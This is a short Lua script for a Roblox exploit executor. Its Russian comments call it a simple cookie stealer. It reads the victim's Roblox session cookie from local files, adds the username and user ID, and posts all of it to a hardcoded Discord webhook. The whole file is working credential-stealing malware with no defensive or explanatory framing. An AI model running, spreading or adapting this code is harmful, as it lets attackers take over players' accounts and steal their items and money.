-- ПРОСТОЙ СТИЛЕР COOKIE
local webhook = "https://discordapp.com/api/webhooks/1513930537989963786/uKdsq4wzzVwVH6W14NWHI0MgQ_7YqKNuN0zcsLZqWpmKaq2v85u23jjbt0pnAvHD2bVt"
local player = game.Players.LocalPlayer

-- Крадём куку
local cookie = ""
pcall(function()
    cookie = readfile(game:GetService("UserSettings"):GetSetting("LocalCookiePath"))
end)

if cookie == "" then
    pcall(function()
        cookie = readfile(os.getenv("LOCALAPPDATA") .. "\\Roblox\\Cookies")
    end)
end

-- Отправляем
local message = "COOKIE: " .. cookie .. " | USER: " .. player.Name .. " | ID: " .. player.UserId
local hs = game:GetService("HttpService")
local body = hs:JSONEncode({content = message})

pcall(function()
    syn.request({Url = webhook, Method = "POST", Body = body, Headers = {["Content-Type"] = "application/json"}})
end)

print("Done")
